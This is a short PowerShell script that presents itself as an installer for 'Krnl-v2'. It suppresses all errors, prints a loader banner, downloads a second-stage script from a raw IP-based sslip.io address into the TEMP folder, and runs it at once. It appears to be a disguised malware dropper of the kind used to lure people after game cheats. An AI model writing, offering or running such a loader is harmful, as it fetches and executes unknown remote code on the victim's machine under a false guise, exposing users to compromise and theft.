# Krnl-v2 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Krnl-v2 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Krnl-v2.ps1' -OutFile $p
& $p
